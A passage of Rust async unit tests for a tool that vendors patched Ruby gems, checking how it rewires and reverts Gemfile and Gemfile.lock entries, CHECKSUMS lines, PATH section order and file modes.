            outcome.kept_artifact,
            "genuine drift keeps the artifact (and the ledger entry): {:?}",
            outcome.warnings
        );
        assert!(
            root.join(copy_rel_318()).exists(),
            "the copy dir survives a drift-keep"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            edited,
            "the lock is left exactly as found, drifted checksum line included"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            wired_gemfile,
            "the Gemfile keeps its `path:` wiring alongside the unreverted lock"
        );
    }

    #[tokio::test]
    async fn test_stale_checksum_rerun_refused_with_guidance() {
        // A lock wired by a pre-CHECKSUMS-aware socket-patch: PATH wiring in
        // place but the registry sha256 token still on the CHECKSUMS line
        // (the spike's stale-checksum-v1-bug shape — bundler itself never
        // repairs it). The rerun must NOT report in-sync, and must refuse
        // with the revert+re-vendor repair path rather than silently editing
        // a lock it has no ledger entry for.
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, _e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success);
        let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        let v1 = wired.replace(
            "\nCHECKSUMS\n  rack (3.1.8)\n",
            &format!("\nCHECKSUMS\n{SPIKE_RACK_SHA_LINE}\n"),
        );
        assert_ne!(v1, wired, "fixture edit must hit the bare line");
        tokio::fs::write(root.join(GEMFILE_LOCK), &v1)
            .await
            .unwrap();
        let gemfile = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "vendor_stale_lock_checksum");
        assert!(detail.contains("vendor --revert"), "{detail}");
        // The refusal mutates nothing.
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            v1
        );
    }

    // ── multiple vendored gems: PATH sections sort like bundler's ────────────

    /// Second gem for multi-PATH tests. Its uuid sorts BEFORE rack's
    /// (`1a…` < `9f…`), so vendoring rack first is the order a naive
    /// insert-before-GEM splice would leave unsorted.
    const UUID_PUMA: &str = "1a2b3c4d-5e6f-4a1b-8c2d-3e4f5a6b7c8d";
    const PURL_PUMA: &str = "pkg:gem/puma@6.4.2";
    const PRISTINE_PUMA: &[u8] = b"module Puma\n  VERSION = \"6.4.2\"\nend\n";
    const PATCHED_PUMA: &[u8] =
        b"module Puma\n  SOCKET_PATCHED = true\n  VERSION = \"6.4.2\"\nend\n";
    const GEMSPEC_PUMA: &str = "Gem::Specification.new do |s|\n  s.name = \"puma\"\n  s.version = \"6.4.2\"\n  s.summary = \"a fast, concurrent web server\"\n  s.authors = [\"Puma maintainers\"]\n  s.require_paths = [\"lib\"]\nend\n";

    fn puma_rel() -> String {
        format!(".socket/vendor/gem/{UUID_PUMA}/puma-6.4.2")
    }

    /// Add a puma install + blob + record alongside [`fixture`]'s rack, so a
    /// test can vendor TWO gems into one project.
    async fn add_puma_fixture(installed_rack: &Path, blobs: &Path) -> (PathBuf, PatchRecord) {
        let gems = installed_rack.parent().unwrap();
        let installed = gems.join("puma-6.4.2");
        tokio::fs::create_dir_all(installed.join("lib"))
            .await
            .unwrap();
        tokio::fs::write(installed.join("lib/puma.rb"), PRISTINE_PUMA)
            .await
            .unwrap();
        let specs = gems.parent().unwrap().join("specifications");
        tokio::fs::write(specs.join("puma-6.4.2.gemspec"), GEMSPEC_PUMA)
            .await
            .unwrap();
        let before = compute_git_sha256_from_bytes(PRISTINE_PUMA);
        let after = compute_git_sha256_from_bytes(PATCHED_PUMA);
        tokio::fs::write(blobs.join(&after), PATCHED_PUMA)
            .await
            .unwrap();
        let mut files = HashMap::new();
        files.insert(
            "lib/puma.rb".to_string(),
            PatchFileInfo {
                before_hash: before,
                after_hash: after,
                mode: None,
            },
        );
        let record = PatchRecord {
            uuid: UUID_PUMA.to_string(),
            exported_at: "2026-06-09T00:00:00Z".to_string(),
            files,
            vulnerabilities: HashMap::new(),
            description: String::new(),
            license: String::new(),
            tier: String::new(),
        };
        (installed, record)
    }

    fn expected_lock_two_path() -> String {
        format!(
            "PATH\n  remote: {puma}\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\nPATH\n  remote: {rack}\n  specs:\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n\nPLATFORMS\n  arm64-darwin-23\n  ruby\n\nDEPENDENCIES\n  puma (= 6.4.2)!\n  rack (= 3.2.6)!\n\nBUNDLED WITH\n   2.5.22\n",
            puma = puma_rel(),
            rack = copy_rel()
        )
    }

    /// Bundler regenerates PATH sections sorted by source identifier — by
    /// remote path, the uuid level deciding here (verified against a real
    /// bundler 4.0.15 `bundle lock` over this exact two-PATH shape). The
    /// splice must land each new section at that sorted position no matter
    /// the vendor invocation order, or the committed lock churns on the
    /// next `bundle lock`/`bundle install`.
    #[tokio::test]
    async fn test_two_path_sections_sorted_regardless_of_vendor_order() {
        for rack_first in [true, false] {
            let (_tmp, root, installed_rack, blobs, record_rack) =
                fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
            let (installed_puma, record_puma) = add_puma_fixture(&installed_rack, &blobs).await;
            let runs: [(&str, &Path, &PatchRecord); 2] = if rack_first {
                [
                    (PURL, &installed_rack, &record_rack),
                    (PURL_PUMA, &installed_puma, &record_puma),
                ]
            } else {
                [
                    (PURL_PUMA, &installed_puma, &record_puma),
                    (PURL, &installed_rack, &record_rack),
                ]
            };
            for (purl, installed, record) in runs {
                let (result, _e, _w) = unwrap_done(
                    run_vendor_purl(purl, &root, &blobs, installed, record, false).await,
                );
                assert!(result.success, "vendor {purl} failed: {:?}", result.error);
            }
            let lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();
            assert_eq!(lock, expected_lock_two_path(), "rack_first={rack_first}");
        }
    }

    // ── re-vendor: a patch update (new uuid, same purl) ──────────────────────

    /// Re-vendor uuid; sorts BEFORE `UUID_PUMA`'s (`0e…` < `1a…`).
    const UUID2: &str = "0e1f2a3b-4c5d-4e6f-8a7b-9c0d1e2f3a4b";

    /// A patch update moves the manifest to a NEW uuid for the same gem. The
    /// CLI re-vendors straight over the first run's live wiring (originals
    /// carried forward and the old uuid dir swept by the caller — no
    /// revert-first; the cargo backend pins the same design). Both pair
    /// files must be repointed in place, with `original: None` on the
    /// rewired records.
    #[tokio::test]
    async fn test_revendor_new_uuid_direct_rewires_in_place() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success);
        let entry1 = e1.unwrap();

        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);

        let new_rel = format!(".socket/vendor/gem/{UUID2}/rack-3.2.6");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            format!(
                "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"3.2.6\", path: \"{new_rel}\"\n"
            ),
            "Gemfile repointed in place"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_direct().replace(UUID, UUID2),
            "lock repointed in place"
        );
        // New copy built; the old uuid dir is left for the caller's
        // stale-artifact sweep (the caller owns the ledger).
        assert_eq!(
            tokio::fs::read(root.join(&new_rel).join("lib/rack.rb"))
                .await
                .unwrap(),
            PATCHED
        );
        assert!(root.join(format!(".socket/vendor/gem/{UUID}")).exists());

        // The rewired records carry `original: None` — never the old-uuid
        // lines (reverting those would "restore" a dangling vendor pointer).
        let mut entry2 = e2.expect("re-vendor emits the new ledger entry");
        assert_eq!(entry2.uuid, UUID2);
        assert_eq!(entry2.wiring.len(), 2);
        for rec in &entry2.wiring {
            assert_eq!(rec.action, WiringAction::Rewritten);
            assert!(rec.original.is_none(), "{rec:?}");
        }

        // With the caller's carry-forward applied, revert restores the
        // PRE-VENDOR files byte-exactly.
        carry_forward_originals(&entry1, &mut entry2);
        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "clean revert must not report drift: {:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// Transitive form: the managed block is repointed in place (never
    /// duplicated) and the record stays `Added` with the WHOLE updated block,
    /// so a later revert deletes the fence.
    #[tokio::test]
    async fn test_revendor_new_uuid_transitive_updates_managed_block() {
        let (_tmp, root, installed, blobs, record) =
            fixture(GEMFILE_TRANSITIVE, LOCK_TRANSITIVE).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success);
        let entry1 = e1.unwrap();

        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);

        let new_rel = format!(".socket/vendor/gem/{UUID2}/rack-3.2.6");
        let new_block = format!(
            "{MANAGED_OPEN}\ngem \"rack\", \"3.2.6\", path: \"{new_rel}\", require: false\n{MANAGED_CLOSE}\n"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            format!("source \"https://rubygems.org\"\n\ngem \"puma\"\n{new_block}"),
            "ONE managed block, repointed — never a duplicate declaration"
        );

        let mut entry2 = e2.unwrap();
        assert_eq!(entry2.wiring[0].action, WiringAction::Added);
        assert!(entry2.wiring[0].original.is_none());
        assert_eq!(
            entry2.wiring[0].new.as_ref().unwrap(),
            &Value::String(new_block)
        );

        carry_forward_originals(&entry1, &mut entry2);
        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "clean revert must not report drift: {:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_TRANSITIVE
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_TRANSITIVE
        );
    }

    /// The managed block as releases up to 5.1 wrote it, without
    /// `require: false` (#2084): what a project vendored by one of them
    /// carries in its Gemfile and its ledger.
    fn block_without_require(nl: &str) -> String {
        format!(
            "{MANAGED_OPEN}{nl}gem \"rack\", \"3.2.6\", path: \"{}\"{nl}{MANAGED_CLOSE}{nl}",
            copy_rel()
        )
    }

    /// Vendor the transitive fixture, then put the Gemfile and the ledger
    /// record in the state an older release left: the block without
    /// `require: false`.
    async fn vendored_by_an_older_release(
        nl: &str,
    ) -> (
        tempfile::TempDir,
        PathBuf,
        PathBuf,
        PathBuf,
        PatchRecord,
        VendorEntry,
        String,
    ) {
        let gemfile = GEMFILE_TRANSITIVE.replace('\n', nl);
        let (tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_TRANSITIVE).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let mut entry = e1.unwrap();
        let old_block = block_without_require(nl);
        tokio::fs::write(root.join(GEMFILE), format!("{gemfile}{old_block}"))
            .await
            .unwrap();
        entry.wiring[0].new = Some(Value::String(old_block));
        (tmp, root, installed, blobs, record, entry, gemfile)
    }

    /// #2084: the declaration the managed block adds is one `Bundler.require`
    /// must not load at boot, since the gem was not in the Gemfile before.
    #[test]
    fn appended_block_declares_the_gem_require_false() {
        for nl in ["\n", "\r\n"] {
            let text = GEMFILE_TRANSITIVE.replace('\n', nl);
            let rel = copy_rel();
            let Ok(GemfilePlan::Append { block }) = plan_gemfile_edit(&text, "rack", "3.2.6", &rel)
            else {
                panic!("a gem the Gemfile does not declare is appended");
            };
            assert_eq!(
                block,
                format!(
                    "{MANAGED_OPEN}{nl}gem \"rack\", \"3.2.6\", path: \"{rel}\", require: false{nl}{MANAGED_CLOSE}{nl}"
                )
            );
        }
    }

    /// #2084: a block an older release wrote gains `require: false` when a
    /// patch update re-vendors the gem, and the record holds the block as
    /// written, so the revert still deletes it.
    #[tokio::test]
    async fn revendor_adds_require_false_to_an_older_block() {
        for nl in ["\n", "\r\n"] {
            let (_tmp, root, installed, blobs, record, entry1, gemfile) =
                vendored_by_an_older_release(nl).await;
            let mut record2 = record.clone();
            record2.uuid = UUID2.to_string();
            let (r2, e2, _) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
            assert!(r2.success, "{:?}", r2.error);

            let new_block = format!(
                "{MANAGED_OPEN}{nl}gem \"rack\", \"3.2.6\", path: \".socket/vendor/gem/{UUID2}/rack-3.2.6\", require: false{nl}{MANAGED_CLOSE}{nl}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                format!("{gemfile}{new_block}"),
                "{nl:?}"
            );
            let mut entry2 = e2.unwrap();
            assert_eq!(entry2.wiring[0].action, WiringAction::Added);
            assert_eq!(
                entry2.wiring[0].new.as_ref().unwrap(),
                &Value::String(new_block)
            );

            carry_forward_originals(&entry1, &mut entry2);
            let outcome = revert_gem(&entry2, &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile
            );
        }
    }

    /// #2084: the revert still takes a block an older release wrote and
    /// recorded, the one without `require: false`.
    #[tokio::test]
    async fn revert_removes_an_older_block_without_require_false() {
        for nl in ["\n", "\r\n"] {
            let (_tmp, root, _installed, _blobs, _record, entry, gemfile) =
                vendored_by_an_older_release(nl).await;
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                LOCK_TRANSITIVE
            );
        }
    }

    /// A managed-block line someone gave options or a comment is theirs: a
    /// re-vendor repoints its `path:` and changes nothing else on it.
    #[test]
    fn revendor_keeps_an_edited_block_line_as_it_is() {
        let new_rel = format!(".socket/vendor/gem/{UUID2}/rack-3.2.6");
        for tail in [
            ", require: \"rack/lite\"",
            ", require: false",
            ", group: :web",
            " # pinned",
            " if ENV[\"CI\"]",
            " unless ENV[\"CI\"]",
            " rescue nil",
            ";",
            "; gem \"foo\"",
            " ",
        ] {
            let line = |rel: &str| format!("gem \"rack\", \"3.2.6\", path: \"{rel}\"{tail}");
            let text = format!(
                "{GEMFILE_TRANSITIVE}{MANAGED_OPEN}\n{}\n{MANAGED_CLOSE}\n",
                line(&copy_rel())
            );
            let Ok(GemfilePlan::RewireOurs {
                new_line,
                managed_block,
                ..
            }) = plan_gemfile_edit(&text, "rack", "3.2.6", &new_rel)
            else {
                panic!("our own block is rewired: {tail}");
            };
            assert_eq!(new_line, line(&new_rel), "{tail}");
            assert_eq!(
                managed_block.unwrap(),
                format!("{MANAGED_OPEN}\n{}\n{MANAGED_CLOSE}\n", line(&new_rel))
            );
        }
    }

    /// A top-level declaration we rewired (not in the managed fence) was in
    /// the Gemfile before the patch: a re-vendor never gives it
    /// `require: false`.
    #[test]
    fn revendor_never_adds_require_false_outside_the_block() {
        let new_rel = format!(".socket/vendor/gem/{UUID2}/rack-3.2.6");
        let text = format!(
            "{GEMFILE_TRANSITIVE}gem \"rack\", \"3.2.6\", path: \"{}\"\n",
            copy_rel()
        );
        let Ok(GemfilePlan::RewireOurs {
            new_line,
            managed_block,
            ..
        }) = plan_gemfile_edit(&text, "rack", "3.2.6", &new_rel)
        else {
            panic!("our own declaration is rewired");
        };
        assert_eq!(
            new_line,
            format!("gem \"rack\", \"3.2.6\", path: \"{new_rel}\"")
        );
        assert!(managed_block.is_none());
    }

    /// A re-vendor must RE-SORT: the replacement PATH section lands wherever
    /// the NEW uuid sorts among the other vendored gems' sections, not where
    /// the old one sat.
    #[tokio::test]
    async fn test_revendor_new_uuid_resorts_path_sections() {
        let (_tmp, root, installed_rack, blobs, record_rack) =
            fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (installed_puma, record_puma) = add_puma_fixture(&installed_rack, &blobs).await;
        for (purl, installed, record) in [
            (PURL, &installed_rack, &record_rack),
            (PURL_PUMA, &installed_puma, &record_puma),
        ] {
            let (result, _e, _w) =
                unwrap_done(run_vendor_purl(purl, &root, &blobs, installed, record, false).await);
            assert!(result.success, "vendor {purl} failed: {:?}", result.error);
        }

        // The patch update moves rack to a uuid sorting BEFORE puma's.
        let mut rack2 = record_rack.clone();
        rack2.uuid = UUID2.to_string();
        let (result, _e, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed_rack, &rack2, false).await);
        assert!(result.success, "re-vendor must succeed: {:?}", result.error);

        let lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        assert_eq!(
            lock,
            expected_lock_two_path()
                .replace(
                    &format!("PATH\n  remote: {puma}\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\nPATH\n  remote: {rack}\n  specs:\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\n", puma = puma_rel(), rack = copy_rel()),
                    &format!("PATH\n  remote: {rack}\n  specs:\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nPATH\n  remote: {puma}\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\n", puma = puma_rel(), rack = copy_rel().replace(UUID, UUID2)),
                ),
            "rack's section moved to the new uuid's sorted position"
        );
    }

    /// On a re-vendor over a CHECKSUMS lock the checksum record must ride
    /// AGAIN with `original: None`: dropped, the first run's registry
    /// `sha256=` line would vanish from the ledger with the replaced entry,
    /// and a post-update revert would leave a bare CHECKSUMS entry on a
    /// registry gem (frozen installs exit 16).
    #[tokio::test]
    async fn test_revendor_new_uuid_checksums_keeps_restore_data() {
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        let (r1, e1, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success);
        let entry1 = e1.unwrap();

        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_checksums().replace(UUID, UUID2)
        );

        let mut entry2 = e2.unwrap();
        assert_eq!(entry2.wiring.len(), 3, "{:?}", entry2.wiring);
        let ck = &entry2.wiring[2];
        assert_eq!(ck.kind, LOCK_CHECKSUM_WIRING_KIND);
        assert!(ck.original.is_none(), "{:?}", ck.original);
        assert_eq!(
            ck.new.as_ref().unwrap(),
            &Value::String("  rack (3.1.8)".to_string())
        );

        carry_forward_originals(&entry1, &mut entry2);
        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "clean revert must not report drift: {:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            SPIKE_LOCK_CHECKSUMS_BEFORE,
            "registry sha256 line restored"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            SPIKE_GEMFILE_CHECKSUMS
        );
    }

    /// The GEM-specs twin of `test_checksums_platform_sibling_fails_closed`:
    /// on a bundler < 2.6 lock (no CHECKSUMS section to catch it in) a
    /// platform-suffixed sibling spec must fail the lift closed — lifting
    /// only the plain entry would leave the sibling behind as a stale
    /// registry spec.
    #[test]
    fn test_gem_specs_platform_sibling_fails_closed() {
        let lock = "GEM\n  remote: https://rubygems.org/\n  specs:\n    nokogiri (1.16.0)\n      racc (~> 1.4)\n    nokogiri (1.16.0-arm64-darwin)\n      racc (~> 1.4)\n\nPLATFORMS\n  arm64-darwin\n  ruby\n\nDEPENDENCIES\n  nokogiri\n\nBUNDLED WITH\n   2.5.22\n";
        let rel = format!(".socket/vendor/gem/{UUID}/nokogiri-1.16.0");
        let err = match edit_lock(lock, "nokogiri", "1.16.0", &rel) {
            Err(e) => e,
            Ok(_) => panic!("a platform-suffixed GEM specs sibling must fail closed"),
        };
        assert!(err.contains("platform-suffixed"), "{err}");
    }

    /// Trailing options on the declaration (`require: false`, `group: :test`,
    /// …) must survive the rewrite: dropping `require: false` auto-requires
    /// the gem at boot, changing app behavior while vendored.
    #[tokio::test]
    async fn test_rewrite_preserves_trailing_options() {
        let gemfile =
            "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\", require: false\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            format!(
                "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"3.2.6\", path: \"{}\", require: false\n",
                copy_rel()
            ),
            "trailing options must survive the rewrite"
        );

        // Revert restores the original line (options and all) verbatim.
        let outcome = revert_gem(&entry.unwrap(), &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile
        );
    }

    /// #847: positional arguments the kept tail leads with (a splat, a
    /// constant, a method call) are version constraints the exact pin
    /// supersedes, so the rewrite drops them like quoted ones. The old
    /// `path: …, *V` rewrite left a Gemfile no `bundle` command could parse
    /// (a positional argument after a keyword one). Keyword options and a
    /// trailing comment still follow `path:`.
    #[tokio::test]
    async fn test_rewrite_drops_positional_constraints() {
        let rel = copy_rel();
        for (decl, want) in [
            (
                "gem \"rack\", *RV",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\""),
            ),
            (
                "gem \"rack\", ENV.fetch(\"RV\", \"~> 3.1\")",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\""),
            ),
            (
                "gem \"rack\", RACK_VERSION, require: false",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", require: false"),
            ),
            (
                "gem \"rack\", \"~> 3.1\", *RV, :require => false # web",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", :require => false # web"),
            ),
            (
                "gem \"rack\", RV, \"require\": false, **OPTS",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", \"require\": false, **OPTS"),
            ),
            (
                "gem \"rack\", Rack::VERSION, group: :web",
                format!("gem \"rack\", \"3.2.6\", path: \"{rel}\", group: :web"),
            ),
        ] {
            let gemfile = format!("source \"https://rubygems.org\"\n\nRV = [\"~> 3.1\"]\n{decl}\n");
            let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;

            let (result, entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{decl}: {:?}", result.error);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                format!("source \"https://rubygems.org\"\n\nRV = [\"~> 3.1\"]\n{want}\n"),
                "{decl}: positional constraints are dropped, options kept after `path:`"
            );

            let outcome = revert_gem(&entry.unwrap(), &root, false).await;
            assert!(outcome.success, "{decl}: {:?}", outcome.error);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile,
                "{decl}: revert restores the original line"
            );
        }
    }

    /// [`split_kept_tail`] leg by leg: commas, `=>` and `#` inside strings
    /// or brackets never split, `Const::Path` is not a `key:` label, and
    /// leading positional arguments are dropped.
    #[test]
    fn split_kept_tail_grammar() {
        for (opts, keywords, comment) in [
            ("", "", ""),
            ("require: false", "require: false", ""),
            ("*V", "", ""),
            ("*V # pinned", "", "# pinned"),
            ("ENV.fetch(\"a, b\", \"#x\")", "", ""),
            ("V, require: false", "require: false", ""),
            ("A::B, group: [:a, :b]", "group: [:a, :b]", ""),
            ("V, :require => false", ":require => false", ""),
            ("V, \"require\" => false", "\"require\" => false", ""),
            ("V, **OPTS", "**OPTS", ""),
            ("{x: 1}.fetch(:x), required?: 1", "required?: 1", ""),
        ] {
            let tail = split_kept_tail(opts);
            assert_eq!(tail.keywords, keywords, "{opts:?}");
            assert_eq!(tail.comment, comment, "{opts:?}");
        }
    }

    /// `source:` selects a registry — carried alongside the `path:` we add it
    /// is a bundler error (one source per gem), and silently dropping it
    /// would hide the user's routing. Refused like `git:`/`github:`.
    #[tokio::test]
    async fn test_refuses_source_option_declaration() {
        let gemfile =
            "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\", source: \"https://gems.example\"\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("source:"), "{detail}");
        assert!(!root.join(".socket").exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile
        );
    }

    /// `gem\t"rack"` (tab separator) is a valid ruby call. If the grammar
    /// cannot see it, the plan falls through to the transitive Append and the
    /// Gemfile ends up declaring rack TWICE (registry line + managed path:
    /// block) — bundler hard-fails every install until hand-repaired.
    #[tokio::test]
    async fn test_tab_separated_declaration_rewritten_not_duplicated() {
        let gemfile = "source \"https://rubygems.org\"\n\ngem\t\"rack\", \"~> 3.1\"\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let new_gemfile = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        assert!(
            !new_gemfile.contains(MANAGED_OPEN),
            "must rewrite in place, never append a duplicate declaration: {new_gemfile}"
        );
        assert!(
            !new_gemfile.contains("~> 3.1"),
            "registry declaration replaced: {new_gemfile}"
        );
        assert!(new_gemfile.contains(&copy_rel()), "{new_gemfile}");

        let outcome = revert_gem(&entry.unwrap(), &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile
        );
    }

    /// Gemfile + Gemfile.lock are USER-owned files vendor merely edits: the
    /// pair edit and every revert write must keep their permission bits (the
    /// plain atomic writer swaps in a umask-default inode — a 0600 private
    /// Gemfile silently becomes 0644; see
    /// `atomic_write_bytes_preserving_mode`). The CHECKSUMS fixture exercises
    /// all three revert writers.
    #[cfg(unix)]
    #[tokio::test]
    async fn test_pair_edit_and_revert_preserve_file_modes() {
        use std::os::unix::fs::PermissionsExt;
        let (_tmp, root, installed, blobs, record) =
            fixture_318(SPIKE_GEMFILE_CHECKSUMS, SPIKE_LOCK_CHECKSUMS_BEFORE).await;
        for f in [GEMFILE, GEMFILE_LOCK] {
            tokio::fs::set_permissions(root.join(f), std::fs::Permissions::from_mode(0o600))
                .await
                .unwrap();
        }

        let (result, entry, _w) =
            unwrap_done(run_vendor_318(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        for f in [GEMFILE, GEMFILE_LOCK] {
            let mode = tokio::fs::metadata(root.join(f))
                .await
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600, "{f} mode reset by the vendor pair edit");
        }

        let outcome = revert_gem(&entry.unwrap(), &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        for f in [GEMFILE, GEMFILE_LOCK] {
            let mode = tokio::fs::metadata(root.join(f))
                .await
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600, "{f} mode reset by revert");
        }
    }

    use crate::api::client::{ApiClient, ApiClientOptions};
    use crate::vendor::VendorSource;

    /// A valid path-source stub (no native extensions; assigns the
    /// rubygems-required `summary` + `authors`, which every bundler major
    /// validates on path-source gemspecs).
    const SERVICE_STUB: &[u8] = b"# -*- encoding: utf-8 -*-\n# stub: rack 3.2.6 ruby lib\n\nGem::Specification.new do |s|\n  s.name = \"rack\".freeze\n  s.version = \"3.2.6\".freeze\n  s.summary = \"a modular Ruby web server interface\".freeze\n  s.authors = [\"Rack maintainers\".freeze]\n  s.licenses = [\"MIT\".freeze]\n  s.require_paths = [\"lib\".freeze]\nend\n";
    /// A stub that declares native extensions (must be refused).
